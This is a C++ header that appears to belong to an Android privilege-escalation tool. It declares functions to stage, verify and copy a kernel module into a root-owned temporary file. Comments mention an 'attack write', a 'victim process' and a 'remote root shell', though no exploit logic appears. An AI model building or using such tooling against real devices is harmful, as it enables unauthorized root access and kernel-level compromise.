#ifndef LSPRIVILEGE_KERNEL_MODULE_TRANSFER_HPP
#define LSPRIVILEGE_KERNEL_MODULE_TRANSFER_HPP

#include <cstdint>
#include <string>

namespace lsprivilege::session::kernel_module {
    /** Record the optional staged module request before runtime setup. */
    [[nodiscard]] int32_t configure(
        const std::string &path,
        const std::string &sha256,
        uint64_t size
    );

    /** Open and stat the configured module before the first attack write. */
    [[nodiscard]] int32_t prepare_staged();

    [[nodiscard]] bool configured() noexcept;
    [[nodiscard]] bool staged() noexcept;
    [[nodiscard]] const std::string &expected_sha256();
    [[nodiscard]] uint64_t expected_size() noexcept;

    /** Open a regular file and require its size to match before returning fd. */
    [[nodiscard]] int32_t open_verified_fd(
        const std::string &path,
        uint64_t expected_size
    );

    /**
     * Copy a native-owned file descriptor into a root-owned 0600 temporary file.
     * The victim process calls this after W2 and before execing the zygote
     * helper, so the remote root shell receives only a path.
     */
    [[nodiscard]] bool copy_fd_to_root_temp(
        int32_t fd,
        uint64_t expected_size,
        std::string &path,
        const std::string &directory = "/data/local/tmp"
    );

    /** Copy the prepared module into a root-owned temporary file. */
    [[nodiscard]] bool copy_staged_to_root_temp(
        std::string &path,
        const std::string &directory = "/data/local/tmp"
    );
}

#endif
